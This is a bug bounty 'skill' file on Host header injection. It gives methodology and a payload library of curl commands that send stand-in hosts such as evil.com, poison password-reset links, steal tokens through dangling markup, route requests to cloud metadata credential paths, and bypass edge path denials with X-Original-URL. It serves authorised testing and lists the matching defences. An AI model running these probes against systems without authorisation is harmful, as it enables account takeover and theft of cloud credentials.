---
name: bb-host-header
description: "Host/forwarded-header trust: reset poisoning, routing bypass, cache poisoning."
---

# Host Header Injection — Bug Bounty Skill

## Overview

Applications frequently name themselves: they build absolute URLs for reset links, key a cache, route
a request, or check a redirect allowlist. When that self-reference is derived from the incoming
`Host` header (or a forwarded variant) rather than from configured configuration, the attacker controls
it.

**The false-positive killer is the source of the host.** A service that builds links from a *fixed
configured base URL* and routes on a trusted value cannot be poisoned through the header. A service
that reflects the request host can. Establish the source before crafting a single request.

The second half of the class is **parser differentials**: a redirect or fetch allowlist that parses a
URL differently from the component that later uses it. One strict parser governing both check and use
is the fix; splitting the parse is the bug.

### The five impacts worth testing

1. **Password-reset token theft** — poison the host during reset so the victim's link points at the
   attacker, leaking the token.
2. **Web cache poisoning** — a reflected host in a cached response serves attacker URLs (or script) to
   every user on that cache key.
3. **Internal panel access** — host-based routing to an internal virtual host the client should not
   reach.
4. **SSRF to cloud metadata** — a server-side request built from the host reaching metadata endpoints.
5. **Routing / access-control bypass** — manipulating the host to route to an unprotected backend
   instance.

## Techniques & Methodology

### 1. Establish where the host comes from

For each place the app names itself, keys a cache, routes, or matches an allowlist, determine whether it
uses a configured base or derives the host from the request. Then test the simplest reflection:

```bash
# provide an arbitrary Host and see whether it is reflected
curl -H "Host: evil.com" http://target.tld/ -v
```

Watch for `evil.com` appearing in: a redirect `Location`, a `<link href>`, a `<script src>`, an absolute
URL in the body, an email the app sends, or a `Set-Cookie` domain.

### 2. Map every host consumer

Trace `Host` and every forwarded variant into absolute-link builders, cache keys, routing decisions, and
redirect/fetch allowlist checks. Each consumer taking the host from the request is a candidate sink.

The headers to test, one at a time:

```http
Host: evil.com
X-Forwarded-Host: evil.com
X-Forwarded-Server: evil.com
X-HTTP-Host-Override: evil.com
Forwarded: host=evil.com
X-Original-URL: /admin
X-Rewrite-URL: /admin
```

Also test the ambiguous forms:

```bash
# duplicate Host - some backends use the second, some caches key on the first
curl -H "Host: target.tld" -H "Host: evil.com" http://target.tld/ -v

# port and userinfo confusion
curl -H "Host: target.tld:evil.com" http://target.tld/ -v
curl -H "Host: target.tld:@evil.com" http://target.tld/ -v

# absolute URL in the request line - some servers route on it instead of Host
curl "http://target.tld/" -H "Host: target.tld" --request-target "http://evil.com/"
```

### 3. Follow the consumer to an impact

- **A poisoned self-URL in a reset or verification email** — the highest-value variant. Trigger the
  reset with a poisoned host, and check whether the link in the captured email points at your server.
  If the token is in the link, you have account takeover, not just a header bug.
- **A reflected host in a cached response** — check for the `X-Cache`/`CF-Cache-Status`/`Age` headers
  and whether the poisoned value is stored. See the cache-poisoning file.
- **Host-based routing to an internal vhost** — enumerate candidate internal hostnames
  (`admin.`, `internal.`, `staging.`) in the `Host` header against a public IP.
- **A parser differential in an allowlist** — a URL that passes the allowlist check but resolves
  elsewhere (see the SSRF and open-redirect files for the parsing tricks).
- **A dangling-markup variant** — a password-reset email whose truncated URL leaks the token to your
  server via dangling markup injection.

**Routing SSRF — the Host steers the proxy upstream.** This is distinct from host *reflection*: the
reverse proxy uses the `Host` value to decide which upstream to forward to, so naming an internal
address routes the request there. Put the internal path on the request line and the internal **host** in
the `Host` header:

```bash
curl -s "https://$TARGET/latest/meta-data/" -H "Host: 169.254.169.254"
curl -s "https://$TARGET/latest/meta-data/iam/security-credentials/" -H "Host: 169.254.169.254"
```

If the proxy's routing is Host-driven, the response is the metadata service's — an SSRF primitive with
no URL parameter involved. Test internal service ports and names the same way.

**Bypassing an edge denial by rewriting the path.** Where the edge blocks a path, two headers ask the
next layer to serve a different one while the real `Host` stays intact:

```bash
curl -s "https://$TARGET/" -H "Host: $TARGET" -H "X-Original-URL: /admin"
curl -s "https://$TARGET/" -H "Host: $TARGET" -H "X-Rewrite-URL: /internal/metrics"
```

The edge sees `/` and permits it; the backend serves `/admin`. This is a path-authorization bypass via
header, and it is worth trying on every request the edge rejects.

**Where to aim, in priority order** (from the surfaces that most often trust the host):

- Any password-reset, forgot-password, email-verification or invite endpoint.
- Any application behind a CDN or reverse proxy (Cloudflare, Varnish, Fastly, Akamai, Nginx, HAProxy).
- OAuth/OIDC authorization endpoints and `/.well-known/openid-configuration`.
- Anything building an absolute URL from the request (set-password links, share links, webhooks).

### 4. Test the defences that hold

- External URLs built from a **fixed configured base**, not the request.
- The `Host` validated against an **allowlist of known hostnames**.
- Forwarded headers **trusted only from a known proxy**, with client-supplied ones stripped at the edge.
- Cache keys covering **every value that varies the response**.
- **One strict parser** whose result both the check and the use share.

Determine which stands at each sink and say so — that is what makes the report actionable.

## Payload / Script Library

Basic reflection and forwarded-header probes:

```bash
curl -H "Host: evil.com" http://target.tld/ -v
curl -H "X-Forwarded-Host: evil.com" http://target.tld/ -v
curl -H "X-Forwarded-Server: evil.com" http://target.tld/ -v
curl -H "X-HTTP-Host-Override: evil.com" http://target.tld/ -v
curl -H "Forwarded: host=evil.com" http://target.tld/ -v
```

Ambiguity and differential forms:

```bash
# duplicate Host: the backend may use the second while the cache keys on the first
curl -H "Host: target.tld" -H "Host: evil.com" http://target.tld/ -v

# port / userinfo confusion
curl -H "Host: target.tld:evil.com" http://target.tld/ -v
curl -H "Host: target.tld:@evil.com" http://target.tld/ -v

# absolute URL in the request line
curl --request-target "http://evil.com/" -H "Host: target.tld" http://target.tld/
```

The password-reset flow, which is the variant to test first:

```
1. Trigger password reset for your own account, with Host (or X-Forwarded-Host) set
   to a host you control.
2. Read the reset email.
3. If the link points at your host and carries the token, that is token theft
   -> account takeover.
```

Routing enumeration against a public IP:

```
Host: admin.target.tld
Host: internal.target.tld
Host: staging.target.tld
Host: localhost
Host: 127.0.0.1
```

Routing SSRF — internal path on the request line, internal host in the header:

```bash
curl -s "https://$TARGET/latest/meta-data/" -H "Host: 169.254.169.254"
curl -s "https://$TARGET/latest/meta-data/iam/security-credentials/" -H "Host: [INTERNAL_IP]"
```

Edge-denial bypass by rewriting the path:

```bash
curl -s "https://$TARGET/" -H "Host: $TARGET" -H "X-Original-URL: /admin"
curl -s "https://$TARGET/" -H "Host: $TARGET" -H "X-Rewrite-URL: /internal/metrics"
```

Dangling markup, for a reset email whose URL is truncated:

```
<a href="https://target.tld/reset?token=SECRET">  ->  inject an unterminated attribute
so the remainder of the body (including the token) is sent to the attacker server
```

## Tools

- **Burp Suite** — Repeater for the one-header-at-a-time matrix; the proxy history to find every place
  an absolute URL is constructed.
- **`curl`** — the fastest way to send an arbitrary `Host`; note that some clients normalise `Host`, so
  verify with the proxy rather than relying on `curl` alone.
- **Your own listener / an email you control** — required to receive the poisoned reset link and prove
  token theft.
- **A cache-status readout** — to detect whether a reflected host was stored (see the cache file).
- **A vhost enumeration wordlist** — for the host-based routing variant.
- **The application's own emails** — verification, invitation and reset mail are where a poisoned
  self-URL becomes visible.

## Testing Checklist

- [ ] Determine, for each self-URL builder, whether the host comes from config or the request.
- [ ] Test `Host`, `X-Forwarded-Host`, `X-Forwarded-Server`, `X-HTTP-Host-Override`, `Forwarded`.
- [ ] Test duplicate `Host` headers and the port/userinfo confusion forms.
- [ ] Test an absolute URL in the request line.
- [ ] Trigger password reset and verification mail; inspect the link for your host.
- [ ] Check whether a reflected host is stored by a cache (cache-status headers).
- [ ] Enumerate internal vhost names against a public IP.
- [ ] Test routing SSRF: an internal path on the request line with an internal host in `Host`.
- [ ] Test `X-Original-URL` / `X-Rewrite-URL` to bypass an edge path denial.
- [ ] Test whether a redirect or fetch allowlist can be split via URL parsing.
- [ ] Check for dangling markup in emails that truncate a URL.
- [ ] Identify which defence is absent (config base, allowlist, proxy trust, single parser).

## Notes & Edge Cases

- **Check the source of the host first.** This single question kills most leads and saves the effort:
  a configured base URL means the header is not a sink.
- **`curl -H "Host: ..."` is not always honoured.** Some HTTP clients and stacks normalise or override
  it. Confirm through Burp or a raw socket if a result looks suspicious.
- **The duplicate-`Host` case is a real differential.** One component may use the first header while
  another uses the second — and a cache may key on one while the backend routes on the other. That
  split is the vulnerability, not either header alone.
- **The reset-email variant is the one that pays.** A reflected host in a page body is low; a poisoned
  reset link carrying the token is account takeover. Lead with what the token reaches.
- **A parser differential is not the same as a reflection.** If the host is never reflected but an
  allowlist parse can be split, the finding is the split, and it belongs in the SSRF or open-redirect
  framing.
- **Cache poisoning via host is a scaling bug.** One poisoned entry serves every user on that key —
  note the cache layer and the key when reporting.
- **Forwarded headers are only trustworthy from a trusted proxy.** If the edge does not strip
  client-supplied `X-Forwarded-Host`, every internal consumer of that header is attacker-controlled.
  That is a single root cause behind several appearances.
- **Some frameworks protect by default.** Confirm rather than assuming either way — check whether the
  app's URL builder uses the configured host.
- **Chain it deliberately.** Host injection plus password reset is the ATO path; host injection plus a
  cache is stored XSS at scale; host injection plus a fetch allowlist is SSRF. Report the chain, not the
  header.
